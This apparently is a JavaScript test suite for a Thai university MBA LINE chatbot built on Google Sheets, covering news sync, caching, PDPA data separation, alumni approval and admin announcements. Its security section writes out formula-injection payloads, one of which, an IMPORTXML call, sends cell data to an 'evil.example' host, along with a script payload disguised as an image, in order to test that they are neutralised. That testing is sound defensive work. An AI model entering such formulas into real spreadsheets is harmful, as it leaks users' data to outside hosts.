  // throttled: second tap within 5 min doesn't re-read Drive; idempotent anyway
  newsFiles.push(mk('FILE_B', 'ประกาศใหม่.pdf', '2026-12-18T00:00:00Z'));
  hook([textEv('ประกาศคณะฯ')], props.WEBHOOK_KEY);
  ok(!ann._data.some(r => r[srcCol] === 'Drive:FILE_B'), 'sync throttled to once per 5 min on taps');
  // staff edit title → not overwritten; menu sync adds new file, installs trigger, show mode doesn't push
  ann._data[freeRow][1] = 'ปฏิทินการศึกษา 2569 (แก้โดยเจ้าหน้าที่)';
  ctx.SpreadsheetApp.getUi = () => ({ alert: () => 'OK' });
  before = sent.line.length;
  let msg = ctx.enableNewsSync();
  ok(/เพิ่มใหม่ 1 รายการ/.test(msg) && triggers.length === 1 && triggers[0].getHandlerFunction() === 'syncNewsFolder' && triggers[0].m === 15, 'menu: sync now + 15-min trigger');
  ok(ann._data[freeRow][1] === 'ปฏิทินการศึกษา 2569 (แก้โดยเจ้าหน้าที่)', 'staff title edit kept');
  ok(sent.line.length === before, 'mode แสดง → no push');
  ok(sheets.Config._data.some(r => r[0] === 'NEWS_FOLDER_SYNC'), 'Config row NEWS_FOLDER_SYNC added');
  ctx.enableNewsSync();
  ok(triggers.length === 1, 'trigger not duplicated');
  // file removed from folder → unticked
  newsFiles = newsFiles.filter(f => f.getId() !== 'FILE_A');
  ctx.syncNewsFolder();
  ok(ann._data[freeRow][7] === false, 'removed file → แสดง unticked');
  // push mode: only files created after NEWS_SYNC_SINCE, once
  sheets.Config._data.find(r => r[0] === 'NEWS_FOLDER_SYNC')[1] = 'แสดงและส่ง';
  sheets.Config._data.filter(r => r[0] === 'AUTO_ANNOUNCE_TO').forEach(r => { r[1] = 'ทุกคน'; });
  props.NEWS_SYNC_SINCE = String(Date.parse('2026-12-18T12:00:00Z'));
  newsFiles.push(mk('FILE_C', 'ประกาศหลังเปิดส่ง.pdf', '2026-12-19T00:00:00Z'));
  before = sent.line.length;
  ctx.syncNewsFolder();
  let call = sent.line.slice(before);
  ok(call.length === 1 && call[0].url.endsWith('/broadcast') && call[0].body.messages[0].altText.includes('ประกาศหลังเปิดส่ง'), 'push mode: new file broadcast, older file (FILE_B) not');
  before = sent.line.length;
  ctx.syncNewsFolder();
  ok(sent.line.length === before, 'push mode: not sent twice');
  sheets.Config._data.find(r => r[0] === 'NEWS_FOLDER_SYNC')[1] = 'ปิด';
  newsFiles.push(mk('FILE_D', 'ปิดอยู่.pdf', '2026-12-19T01:00:00Z'));
  ctx.syncNewsFolder();
  ok(!ann._data.some(r => r[srcCol] === 'Drive:FILE_D'), 'NEWS_FOLDER_SYNC=ปิด → no sync');
}
// --- security hardening ---
{
  // formula injection: values typed by a student (or a LINE display name) never become sheet formulas
  verifyAs = { sub: 'U_eve', name: '=HYPERLINK("https://evil.example","x")' };
  for (const k in cache) delete cache[k];
  api('requestOtp', { email: 'eve@ubu.ac.th' });
  const evil = { ...profile, studentId: '6699999999', nameTh: '=IMPORTXML("https://evil.example/?d="&C2,"//a")', cohort: '+SUM(1)', phone: '+66812345678' };
  quoted.length = 0;
  let r = api('verifyOtp', { email: 'eve@ubu.ac.th', code: codeFromMail(), profile: evil, photo });
  ok(r.ok, 'verify with odd input still works');
  ok(quoted.includes("'" + evil.nameTh) && quoted.includes("'" + evil.cohort) && quoted.includes("'" + verifyAs.name), 'formula-looking input stored as text');
  ok(!quoted.some(v => v === "'+66812345678"), 'plain +phone not quoted');
  const eve = G.readRows_('Students').find(x => x.line_user_id === 'U_eve');
  ok(eve.name_th === evil.nameTh && r.card.nameTh === evil.nameTh, 'text shows unchanged to staff/card');
  // per-email OTP limit: many LINE accounts cannot flood one inbox
  for (const k in cache) delete cache[k];
  const mails0 = sent.mails.length;
  let last;
  for (let i = 0; i < 10; i++) { verifyAs = { sub: 'U_spam' + i, name: 'S' }; last = api('requestOtp', { email: 'victim@ubu.ac.th' }); }
  ok(sent.mails.length - mails0 === 6 && last.error === 'limit', 'max 6 codes per email per day across LINE accounts');
  verifyAs = { sub: 'U_long', name: 'L' };
  ok(api('requestOtp', { email: 'a'.repeat(120) + '@ubu.ac.th' }).error === 'email_domain', 'over-long email rejected');
  // photo must really be JPEG/PNG and within size before decoding
  for (const k in cache) delete cache[k];
  api('requestOtp', { email: 'photo.t@ubu.ac.th' });
  const c = codeFromMail();
  const p2 = { ...profile, studentId: '6688888888' };
  const notJpeg = 'data:image/jpeg;base64,' + Buffer.from('<script>alert(1)</script>').toString('base64');
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: notJpeg }).error === 'photo', 'non-image bytes rejected');
  const pngLabelledJpeg = 'data:image/png;base64,' + Buffer.from([0xFF, 0xD8, 0xFF, 0xE0, 1, 2]).toString('base64');
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: pngLabelledJpeg }).error === 'photo', 'type/bytes mismatch rejected');
  const huge = 'data:image/jpeg;base64,' + '/9j/'.repeat(1100000);
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: huge }).error === 'photo', 'oversize rejected before decode');
  const png = 'data:image/png;base64,' + Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]).toString('base64');
  ok(api('verifyOtp', { email: 'photo.t@ubu.ac.th', code: c, profile: p2, photo: png }).ok, 'real PNG accepted');
  // old sheet header "(Canva)" still read as schedule link after rename
  sheets.Programs._data[0][2] = 'ลิงก์ตารางเรียน (Canva)';
  ok(G.readRows_('Programs')[0].schedule_url && /REGULAR/.test(G.readRows_('Programs')[0].schedule_url), 'old Programs header still maps to schedule_url');
  // checkSetup reports public sharing of the PII sheet / photo folder
  const origFile = ctx.DriveApp.getFileById, origFolder = ctx.DriveApp.getFolderById;
  ctx.DriveApp.getFileById = id => id === 'SHEET1' ? { getSharingAccess: () => 'ANYONE_WITH_LINK' } : origFile(id);
  ctx.DriveApp.getFolderById = id => id === 'FOLDER1' ? { getSharingAccess: () => 'PRIVATE' } : origFolder(id);
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  const cs = ctx.checkSetup();
  ok(/❌ ชีตฐานข้อมูล.*ต้องปิด/.test(cs) && /✅ โฟลเดอร์รูปถ่ายนักศึกษา: จำกัด/.test(cs), 'checkSetup flags public sheet, private folder ok');
  ok(/ดึงประกาศจาก Drive ทุก 15 นาที: เปิดอยู่/.test(cs), 'checkSetup shows news-sync trigger');
  ctx.DriveApp.getFileById = origFile; ctx.DriveApp.getFolderById = origFolder;
}
// --- speed: cached sheet reads, token cache, lazy photo ---
{
  const raw = (events) => G.doPost({ postData: { contents: JSON.stringify({ destination: 'x', events }) }, parameter: { key: props.WEBHOOK_KEY } }).body;
  const rawApi = (action, data = {}, token = 'good') => G.doPost({ postData: { contents: JSON.stringify({ action, idToken: token, ...data }) }, parameter: {} }).body;
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  for (const k in cache) delete cache[k];
  raw([textEv('ไม่ได้รับรหัสเลยค่ะ')]); raw([textEv('ตารางเรียน')]); raw([textEv('ติดต่อเรา')]); // first time: read + store
  reads.n = 0;
  raw([textEv('ไม่ได้รับรหัสเลยค่ะ')]); raw([textEv('ตารางเรียน')]); raw([textEv('ติดต่อเรา')]);
  ok(reads.n === 0, 'repeat chat replies read no sheet (cache hit)');
  ok(lastReply().messages[0].contents.type === 'carousel', 'cached contacts still render');
  // staff edits a FAQ answer → onEdit → next reply shows the new answer
  const q2 = sheets.FAQ._data.findIndex(r => r[0] === 'q2');
  sheets.FAQ._data[q2][3] = 'คำตอบใหม่จากเจ้าหน้าที่';
  ctx.onEdit();
  raw([textEv('ไม่ได้รับรหัสเลยค่ะ')]);
  ok(lastReply().messages[0].contents.body.contents[2].text === 'คำตอบใหม่จากเจ้าหน้าที่', 'staff edit shows immediately after onEdit');
  // dates survive the cache (announcement date formatting unchanged)
  sheets.Announcements._data.push(A([new Date('2026-12-20T03:00:00Z'), 'ทดสอบวันที่', '', '', '', true]));
  ctx.onEdit();
  raw([textEv('ประกาศคณะฯ')]); const fresh = JSON.stringify(lastReply());
  raw([textEv('ประกาศคณะฯ')]); const cached = JSON.stringify(lastReply());
  ok(fresh === cached && fresh.includes('ทดสอบวันที่') && /"text":"[^"]*2026"/.test(fresh), 'cached announcements identical (dates kept)');
  // revoke via sheet edit takes effect at once
  const ai = sheets.Students._data.findIndex(r => r[13] === 'U_alice');
  rawApi('status');
  sheets.Students._data[ai][1] = 'ระงับ'; ctx.onEdit();
  ok(rawApi('status').state === 'revoked', 'revoke visible immediately');
  sheets.Students._data[ai][1] = 'ยืนยันแล้ว'; ctx.onEdit();
  // status: 1 Students read, then cached
  rawApi('status'); reads.n = 0; rawApi('status');
  ok(reads.n === 0, 'second status call reads no sheet');
  // lite status: no photo in payload, photo fetched separately
  const lite = rawApi('status', { lite: true });
  ok(lite.state === 'verified' && lite.card.photo === '' && lite.card.photoId, 'lite status has photoId, no photo bytes');
  const ph = rawApi('photo');
  ok(ph.ok && ph.photo.startsWith('data:image/') && ph.photoId === lite.card.photoId, 'photo action returns own photo');
  verifyAs = { sub: 'U_new', name: 'N' };
  ok(rawApi('photo').error === 'not_verified', 'photo needs verified account');
  // token verification cached only when LINE gives exp
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  reads.verify = 0; rawApi('status', {}, 'jwt-exp'); rawApi('status', {}, 'jwt-exp');
  ok(reads.verify === 1, 'id token verified with LINE once, then cached');
  reads.verify = 0; rawApi('status', {}, 'bad'); rawApi('status', {}, 'bad');
  ok(reads.verify === 2, 'bad tokens never cached');
  ok(rawApi('status', {}, 'x'.repeat(5000)).error === 'auth', 'over-long token rejected');
  // writes by the bot itself invalidate the cache (no onEdit for script writes)
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  rawApi('requestOtp', { email: 'somying.j@ubu.ac.th' });
  rawApi('verifyOtp', { email: 'somying.j@ubu.ac.th', code: codeFromMail(), profile: { ...profile, cohort: '27' }, photo, lite: true });
  ok(rawApi('status', { lite: true }).card.cohort === '27', 'own write visible next request');
  // menu / triggers always read the live sheet
  reads.n = 0; ctx.getConfig_(); ctx.getConfig_();
  ok(reads.n === 2, 'outside web requests: no cache');
}
// --- PDPA: split content into a separate spreadsheet ---
{
  const triggers = [];
  ctx.ScriptApp.getProjectTriggers = () => triggers.slice();
  ctx.ScriptApp.deleteTrigger = t => triggers.splice(triggers.indexOf(t), 1);
  ctx.ScriptApp.newTrigger = fn => ({
    forSpreadsheet: id => ({ onEdit: () => ({ create: () => { const t = { getHandlerFunction: () => fn, id }; triggers.push(t); return t; } }) }),
    timeBased: () => ({ everyMinutes: () => ({ create: () => { const t = { getHandlerFunction: () => fn }; triggers.push(t); return t; } }), everyHours: h => ({ create: () => { const t = { getHandlerFunction: () => fn, h }; triggers.push(t); return t; } }) }),
  });
  triggers.push({ getHandlerFunction: () => 'onAnnouncementEdit' }, { getHandlerFunction: () => 'syncNewsFolder' });
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  const officeBefore = sheets.Config._data.find(r => r[0] === 'OFFICE_PHONE')[1];
  const annCount = sheets.Announcements._data.length;
  ctx.splitContentSheet();
  const B = books[props.CONTENT_SHEET_ID];
  ok(B && B !== spreadsheet, 'content spreadsheet created');
  ok(['FAQ', 'Announcements', 'Contacts', 'Programs', 'Settings'].every(n => B.getSheetByName(n)) && !B.getSheetByName('Admins') && !B.getSheetByName('Sheet1'), 'content tabs in new file');
  ok(Object.keys(sheets).sort().join() === 'Config,Events,Log,Students', 'main file keeps only Students/Config/Log/Events');
  ok(B._sheets.Announcements._data.length === annCount, 'announcements moved intact');
  ok(!sheets.Config._data.some(r => r[0] === 'OFFICE_PHONE') && B._sheets.Settings._data.find(r => r[0] === 'OFFICE_PHONE')[1] === officeBefore, 'office settings moved to Settings');
  ok(sheets.Config._data.some(r => r[0] === 'ALLOWED_EMAIL_DOMAINS') && !B._sheets.Settings._data.some(r => r[0] === 'ALLOWED_EMAIL_DOMAINS'), 'security config stays in main file');
  ok(triggers.some(t => t.getHandlerFunction() === 'onContentEdit' && t.id === B.getId()) && !triggers.some(t => t.getHandlerFunction() === 'onAnnouncementEdit') && triggers.some(t => t.getHandlerFunction() === 'syncNewsFolder'), 'edit trigger moved to content file');
  ok(/PDPA/.test(spreadsheet._name), 'main file renamed as PDPA');
  ctx.splitContentSheet();
  ok(Object.keys(books).length === 2, 'split is idempotent');
  // bot keeps working from the content file
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('tel:045353000'), 'contact reply uses Settings in content file');
  hook([textEv('ใช้ gmail ได้ไหม')], props.WEBHOOK_KEY);
  ok(lastReply().messages[0].type === 'flex', 'FAQ from content file');
  hook([textEv('ตารางเรียน')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('LOGI'), 'schedule from content file');
  ok(api('status').state === 'verified', 'student lookup in main file');
  // staff cannot weaken security from the content file
  B._sheets.Settings._data.push(['ALLOWED_EMAIL_DOMAINS', 'gmail.com', ''], ['OFFICE_HOURS', '08:30–16:30', '']);
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  ok(api('requestOtp', { email: 'x@gmail.com' }).error === 'email_domain', 'security keys in Settings ignored');
  hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('08:30–16:30'), 'content keys in Settings applied');
  // staff edit in content file → onContentEdit: cache cleared + tick sends announcement
  const ann = B._sheets.Announcements;
  for (const k in cache) delete cache[k];
  hook([textEv('ติดต่อเรา')], props.WEBHOOK_KEY);
  B._sheets.Settings._data.filter(r => r[0] === 'OFFICE_HOURS').forEach(r => { r[1] = '09:00–15:00'; });
  ann._data.push(A(['2026-12-21', 'ประกาศจากไฟล์เนื้อหา', '', '', '', true]));
  sheets.Config._data.filter(r => r[0] === 'AUTO_ANNOUNCE_TO').forEach(r => { r[1] = 'ทุกคน'; });
  const before = sent.line.length;
  ctx.onContentEdit({ range: { getSheet: () => ann, getRow: () => ann._data.length, getColumn: () => 8, getNumRows: () => 1, getNumColumns: () => 1 }, source: { toast() {} } });
  ok(sent.line.slice(before).some(x => x.url.endsWith('/broadcast') && JSON.stringify(x.body).includes('ประกาศจากไฟล์เนื้อหา')), 'tick in content file broadcasts');
  G.doPost({ postData: { contents: JSON.stringify({ destination: 'x', events: [textEv('ติดต่อเรา')] }) }, parameter: { key: props.WEBHOOK_KEY } });
  ok(JSON.stringify(lastReply()).includes('09:00–15:00'), 'content edit visible without main-file onEdit');
  // Log no longer stores full email / student id
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  verifyAs = { sub: 'U_mask', name: 'M' };
  api('requestOtp', { email: 'mask.test@ubu.ac.th' });
  api('verifyOtp', { email: 'mask.test@ubu.ac.th', code: codeFromMail(), profile: { ...profile, studentId: '6677777123' }, photo });
  const logs = sheets.Log._data.map(r => r.join(' ')).join('\n');
  ok(logs.includes('ma***@ubu.ac.th') && logs.includes('66***123') && !logs.includes('mask.test@') && !logs.includes('6677777123'), 'log masks email + student id');
  ok(G.readRows_('Students').some(r => r.email === 'mask.test@ubu.ac.th'), 'Students still has full data');
  // menu send in split mode asks for row number
  const ui = { ButtonSet: { YES_NO_CANCEL: 'ync', OK_CANCEL: 'oc' }, Button: { YES: 'YES', NO: 'NO', CANCEL: 'CANCEL', CLOSE: 'CLOSE', OK: 'OK' },
    prompt: () => ({ getSelectedButton: () => 'OK', getResponseText: () => String(ann._data.length) }), alert: (...a) => a.length > 2 ? 'NO' : 'OK' };
  ctx.SpreadsheetApp.getUi = () => ui; ctx.SpreadsheetApp.getActiveSheet = () => sheets.Students;
  const b2 = sent.line.length;
  ctx.sendAnnouncementForSelectedRow();
  ok(sent.line.slice(b2).some(x => x.url.endsWith('/multicast')), 'admin menu sends by row number from content file');
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  ok(/แยกไฟล์เนื้อหาแล้ว/.test(ctx.checkSetup()), 'checkSetup shows split');
  ctx.setup();
  ok(Object.keys(sheets).sort().join() === 'Config,Events,Log,Students' && B.getSheetByName('Settings'), 'setup after split does not recreate content tabs in main file');
}

// ===================== v10: Events / ศิษย์เก่า / แอดมินผ่าน LINE / Dashboard =====================
{
  const B = books[props.CONTENT_SHEET_ID];
  const ann = B._sheets.Announcements;
  const pbEv = (data, user) => ({ type: 'postback', replyToken: 'rt', source: { type: 'user', userId: user }, postback: { data } });
  const imgEv = user => ({ type: 'message', replyToken: 'rt', source: { type: 'user', userId: user }, message: { type: 'image', id: 'M1' } });
  const ev = () => sheets.Events._data.slice(1);
  const allText = () => JSON.stringify(sent.line.map(x => x.body));
  // --- Events: pseudonymous, masked, labelled ---
  const e0 = ev().length;
  hook([textEv('ตารางเรียน'), textEv('ขอเบอร์ 081-234-5678 กับ me@ex.org หน่อย'), textEv('ใช้ gmail ได้ไหม'), pbEv('faq', 'U_alice'), { type: 'follow', replyToken: 'rt', source: { type: 'user', userId: 'U_f' } }], props.WEBHOOK_KEY);
  const rows = ev().slice(e0);
  ok(rows.length === 5, 'one event row per LINE event');
  ok(rows.every(r => !String(r[1]).includes('U_') && String(r[1]).length === 12), 'user stored as 12-char pseudonym');
  ok(rows[0][4] === 'ตารางเรียน' && rows[0][6] === 'ใช่' && rows[0][2] === 'นักศึกษาปัจจุบัน', 'menu tap logged with label + group');
  ok(rows[1][4] === 'ตอบไม่ได้' && rows[1][6] === 'ไม่' && !/081|ex\.org|me@/.test(rows[1][5]) && /\[ตัวเลข\]/.test(rows[1][5]) && /\[อีเมล\]/.test(rows[1][5]), 'unanswered text logged with phone/email masked');
  ok(/^FAQ: /.test(rows[2][4]) && rows[3][3] === 'กดปุ่ม' && rows[4][3] === 'เพิ่มเพื่อน' && rows[4][2] === 'ยังไม่ยืนยัน', 'FAQ hit, postback, follow');
  ok(!sheets.Log._data.some(r => String(r[3]).includes('081-234-5678')), 'chat text never in Log');

  // --- admin pairing via sheet menu ---
  hook([textEv('แอดมิน', 'U_admin')], props.WEBHOOK_KEY);
  ok(/เจ้าหน้าที่ MBA จะตอบกลับในแชทนี้/.test(lastReply().messages[0].text) && lastReply().messages[0].quickReply && !lastReply().messages[0].text.includes('U_admin'), 'non-admin typing แอดมิน: told staff will reply in chat (no menu, no userId)');
  ok(sheets.Log._data.some(r => r[1] === 'admin_request' && r[2] === 'U_admin'), 'admin request logged');
  hook([pbEv('adm:new', 'U_admin')], props.WEBHOOK_KEY);
  ok(!cache['adm:U_admin'], 'non-admin postback ignored');
  const alerts = [];
  ctx.SpreadsheetApp.getUi = () => ({ ButtonSet: { OK_CANCEL: 'oc', YES_NO_CANCEL: 'ync' }, Button: { OK: 'OK', YES: 'YES' }, alert: m => alerts.push(m), prompt: (...a) => { alerts.push(a.join(' | ')); return { getSelectedButton: () => 'OK', getResponseText: () => '1' }; } });
  let b0 = sent.line.length;
  ctx.addLineAdmin();
  ok(/Staff admin/.test(alerts[0]) && G.getConfig_().ADMIN_LINE_IDS === 'U_admin', 'addLineAdmin lists request by LINE name and saves id');
  ok(sent.line.slice(b0).some(x => x.body.to === 'U_admin'), 'new admin notified');
  ctx.SpreadsheetApp.getUi = () => { throw new Error('no ui'); };
  hook([textEv('แอดมิน', 'U_admin')], props.WEBHOOK_KEY);
  ok(lastReply().messages[0].altText === 'เมนูผู้ดูแล UBS MBA', 'admin gets admin menu');
  hook([textEv('ตารางเรียน', 'U_admin')], props.WEBHOOK_KEY);
  ok(lastReply().messages[0].contents.type === 'carousel', 'admin sees every program schedule');

  // --- alumni apply (no university email, no OTP) ---
  verifyAs = { sub: 'U_alum', name: 'Alum' };
  const ap = { nameTh: 'สมชาย ศิษย์เก่า', program: 'MBA ภาคปกติ', cohort: 'จบปี 2560', consent: true };
  ok(api('alumniApply', { profile: ap }).error === 'alumni_contact', 'alumni needs one of id/email/phone');
  ok(api('alumniApply', { profile: { ...ap, email: 'not-an-email' } }).error === 'email', 'bad email rejected');
  // default: ยืนยันอัตโนมัติ ไม่ต้องรอแอดมิน
  verifyAs = { sub: 'U_auto', name: 'Auto' };
  b0 = sent.line.length;
  r = api('alumniApply', { profile: { ...ap, nameTh: 'สมศรี จบแล้ว', email: 'somsri@hotmail.com' } });
  ok(r.ok && r.state === 'alumni' && api('status').state === 'alumni', 'alumni auto-confirmed by default');
  const autoRow = G.readRows_('Students').find(x => x.line_user_id === 'U_auto');
  ok(autoRow.status === 'ศิษย์เก่า' && autoRow.verified_at && /ยืนยันศิษย์เก่าอัตโนมัติ/.test(autoRow.note), 'auto row saved as ศิษย์เก่า');
  ok(!sent.line.slice(b0).some(x => x.url.endsWith('/multicast')), 'auto mode: admins not bothered');
  ok(sent.line.slice(b0).some(x => x.body.to === 'U_auto' && /ยืนยันศิษย์เก่า MBA เรียบร้อย/.test(JSON.stringify(x.body))), 'auto mode: alumnus welcomed in chat');
  ok(sheets.Log._data.some(r => r[1] === 'alumni_auto' && r[2] === 'U_auto'), 'auto confirm logged');
  // staff marks a fake as ไม่อนุมัติ → re-apply waits for admin even in auto mode
  { const stH = sheets.Students._data[0]; const ri = sheets.Students._data.findIndex(x => x.includes('U_auto')); sheets.Students._data[ri][stH.indexOf('สถานะ')] = 'ไม่อนุมัติ'; }
  b0 = sent.line.length;
  ok(api('alumniApply', { profile: { ...ap, nameTh: 'สมศรี จบแล้ว', email: 'somsri@hotmail.com' } }).state === 'pending', 'rejected-by-staff cannot auto-confirm again');
  ok(sent.line.slice(b0).some(x => x.url.endsWith('/multicast') && JSON.stringify(x.body).includes('adm:ok:U_auto')), 'admins asked to approve the re-apply');
  // manual mode
  const apRow = books[props.CONTENT_SHEET_ID]._sheets.Settings._data.find(r => r[0] === 'ALUMNI_APPROVAL');
  ok(apRow && apRow[1] === 'อัตโนมัติ', 'ALUMNI_APPROVAL is a staff setting (content file Settings)');
  apRow[1] = 'แอดมินอนุมัติ';
  verifyAs = { sub: 'U_alum', name: 'Alum' };
  b0 = sent.line.length;
  r = api('alumniApply', { profile: { ...ap, phone: '089-111-2222', email: 'Somchai@Gmail.com', hint: 'IS เรื่องโลจิสติกส์ อ.ที่ปรึกษา ดร.เอ' } });
  ok(r.ok && r.state === 'pending', 'manual mode: alumni request pending (gmail ok)');
  const alumRow = G.readRows_('Students').find(x => x.line_user_id === 'U_alum');
  ok(alumRow.status === 'รออนุมัติ (ศิษย์เก่า)' && alumRow.email === 'somchai@gmail.com' && alumRow.phone === '0891112222' && /ข้อมูลช่วยยืนยัน: IS/.test(alumRow.note), 'pending row saved');
  const notify = sent.line.slice(b0).find(x => x.url.endsWith('/multicast'));
  ok(notify && notify.body.to.join() === 'U_admin' && JSON.stringify(notify.body).includes('adm:ok:U_alum'), 'admins get approve/reject buttons');
  ok(api('status').state === 'pending', 'status pending');
  hook([textEv('ตารางเรียน', 'U_alum')], props.WEBHOOK_KEY);
  ok(/รอเจ้าหน้าที่/.test(lastReply().messages[0].text), 'pending: schedule locked');
  hook([pbEv('adm:pending', 'U_admin')], props.WEBHOOK_KEY);
  ok(JSON.stringify(lastReply()).includes('สมชาย ศิษย์เก่า') && JSON.stringify(lastReply()).includes('ดร.เอ'), 'admin pending list shows request + hint');
  hook([pbEv('adm:ok:U_auto', 'U_admin')], props.WEBHOOK_KEY);
  b0 = sent.line.length;
  hook([pbEv('adm:ok:U_alum', 'U_admin')], props.WEBHOOK_KEY);
  ok(G.readRows_('Students').find(x => x.line_user_id === 'U_alum').status === 'ศิษย์เก่า', 'approved → ศิษย์เก่า');
  ok(sent.line.slice(b0).some(x => x.body.to === 'U_alum' && /ยืนยันศิษย์เก่า MBA เรียบร้อย/.test(JSON.stringify(x.body))), 'alumnus told in chat');
  hook([pbEv('adm:ok:U_alum', 'U_admin')], props.WEBHOOK_KEY);
  ok(/ดำเนินการไปแล้ว/.test(lastReply().messages[0].text), 'second admin tap is harmless');
  ok(api('status').state === 'alumni' && api('status').alumni.cohort === 'จบปี 2560', 'status alumni');
  hook([textEv('ตารางเรียน', 'U_alum')], props.WEBHOOK_KEY);
  ok(/เฉพาะนักศึกษาปัจจุบัน/.test(lastReply().messages[0].text) && !JSON.stringify(lastReply()).includes('canva.com'), 'alumni: schedule locked');
  hook([textEv('บัตรนักศึกษา', 'U_alum')], props.WEBHOOK_KEY);
  ok(/ศิษย์เก่า MBA แล้ว/.test(lastReply().messages[0].text), 'alumni: card menu explains alumni status');
  ok(api('alumniApply', { profile: { ...ap, phone: '0891112222' } }).state === 'alumni', 're-apply after approval is a no-op');
  verifyAs = { sub: 'U_alice', name: 'Alice' };
  ok(api('alumniApply', { profile: { ...ap, phone: '0891112222' } }).error === 'already_student', 'current student cannot self-switch to alumni');
  // reject path
  verifyAs = { sub: 'U_rej', name: 'R' };
  api('alumniApply', { profile: { ...ap, nameTh: 'คนไม่ใช่', studentId: '5512345' } });
  hook([pbEv('adm:no:U_rej', 'U_admin')], props.WEBHOOK_KEY);
  ok(G.readRows_('Students').find(x => x.line_user_id === 'U_rej').status === 'ไม่อนุมัติ' && api('status').state === 'rejected', 'rejected');
  ok(api('alumniApply', { profile: { ...ap, nameTh: 'คนไม่ใช่', studentId: '5512345', hint: 'เพิ่มข้อมูล' } }).state === 'pending', 'rejected user can re-apply');
  for (let i = 0; i < 3; i++) api('alumniApply', { profile: { ...ap, nameTh: 'คนไม่ใช่', studentId: '5512345' } });
  ok(api('alumniApply', { profile: { ...ap, nameTh: 'คนไม่ใช่', studentId: '5512345' } }).error === 'limit', 'alumni requests limited per day');

  // --- audience: alumni-only announcement ---
  const H = ann._data[0];
  ok(H.indexOf('ส่งนักศึกษาปัจจุบัน') === 5 && H.indexOf('ส่งศิษย์เก่า') === 6 && H.indexOf('แสดง') === 7 && H.indexOf('ส่งถึง') < 0, 'content file: two audience ticks before แสดง');
  const annRow = (title, aud) => { const r = ['2026-12-25', title, 'ละเอียด', '', '', aud !== 'ศิษย์เก่า', aud !== 'นักศึกษาปัจจุบัน', true, '', '']; return r; };
  ann._data.push(annRow('งานคืนสู่เหย้าศิษย์เก่า', 'ศิษย์เก่า'), annRow('สอบกลางภาค', 'นักศึกษาปัจจุบัน'));
  hook([textEv('ประกาศคณะฯ', 'U_alum')], props.WEBHOOK_KEY);
  let t = JSON.stringify(lastReply());
  ok(t.includes('งานคืนสู่เหย้าศิษย์เก่า') && !t.includes('สอบกลางภาค'), 'alumni see alumni + general news, not student-only');
  hook([textEv('ประกาศคณะฯ', 'U_alice')], props.WEBHOOK_KEY);
  t = JSON.stringify(lastReply());
  ok(!t.includes('งานคืนสู่เหย้าศิษย์เก่า') && t.includes('สอบกลางภาค'), 'students do not see alumni-only news');
  ann._data[ann._data.length - 2][7] = false; ann._data[ann._data.length - 1][7] = false;
  ann._data.push(annRow('สัมมนาศิษย์เก่า', 'ศิษย์เก่า'));
  b0 = sent.line.length;
  ctx.onContentEdit({ range: { getSheet: () => ann, getRow: () => ann._data.length, getColumn: () => 8, getNumRows: () => 1, getNumColumns: () => 1 }, source: { toast() {} } });
  let call = sent.line.slice(b0).filter(x => /multicast|broadcast/.test(x.url));
  ok(call.length === 1 && call[0].url.endsWith('/multicast') && call[0].body.to.slice().sort().join() === 'U_alum,U_auto', 'tick with ส่งถึง=ศิษย์เก่า → multicast to alumni only (not broadcast)');

  // --- admin announcement from phone: title → detail → photo → audience → preview → send ---
  hook([pbEv('adm:new', 'U_admin')], props.WEBHOOK_KEY);
  hook([textEv('งานรวมรุ่น MBA 2570', 'U_admin')], props.WEBHOOK_KEY);
  ok(/2\/4/.test(lastReply().messages[0].text), 'title → asks detail');
  hook([textEv('ประกาศ', 'U_admin')], props.WEBHOOK_KEY);
  ok(lastReply().messages[0].type === 'flex' && cache['adm:U_admin'], 'rich-menu tap during draft still works and keeps the draft');
  hook([textEv('เสาร์ 10 ม.ค. 18:00 โรงแรมสุนีย์', 'U_admin')], props.WEBHOOK_KEY);
  ok(/3\/4/.test(lastReply().messages[0].text), 'detail → asks photo');
  hook([imgEv('U_admin')], props.WEBHOOK_KEY);
  ok(/4\/4/.test(lastReply().messages[0].text) && JSON.parse(cache['adm:U_admin']).image.startsWith('https://lh3.googleusercontent.com/d/'), 'photo saved to Drive → image link');
  hook([pbEv('adm:aud:alumni', 'U_admin')], props.WEBHOOK_KEY);
  const pv = lastReply().messages;
  ok(pv[0].type === 'image' && /=w480$/.test(pv[0].previewImageUrl) && pv[1].type === 'flex' && /ศิษย์เก่า 2 คน/.test(pv[2].text), 'preview: full image + text + audience count');
  b0 = sent.line.length;
  const evBefore = ev().length;
  hook([pbEv('adm:send', 'U_admin')], props.WEBHOOK_KEY);
  call = sent.line.slice(b0).filter(x => /multicast|broadcast/.test(x.url));
  ok(call.length === 1 && call[0].body.to.slice().sort().join() === 'U_alum,U_auto' && call[0].body.messages[0].type === 'image', 'sent to alumni with picture first');
  ok(/ส่งแล้ว ✅ ถึงศิษย์เก่าที่ยืนยันแล้ว 2 คน/.test(lastReply().messages[0].text), 'admin gets confirmation');
  const saved = G.readRows_('Announcements').find(x => x.title === 'งานรวมรุ่น MBA 2570');
  ok(saved && saved.aud_alumni === true && saved.aud_students === false && /^LINE: Staff/.test(saved.source) && /ศิษย์เก่าที่ยืนยันแล้ว/.test(saved.sent_at) && truthy(saved.show), 'saved in Announcements with audience/source/sent stamp');
  ok(ev().slice(evBefore).every(r => r[2] === 'แอดมิน' && r[5] === ''), 'admin activity logged without draft text');
  hook([pbEv('adm:send', 'U_admin')], props.WEBHOOK_KEY);
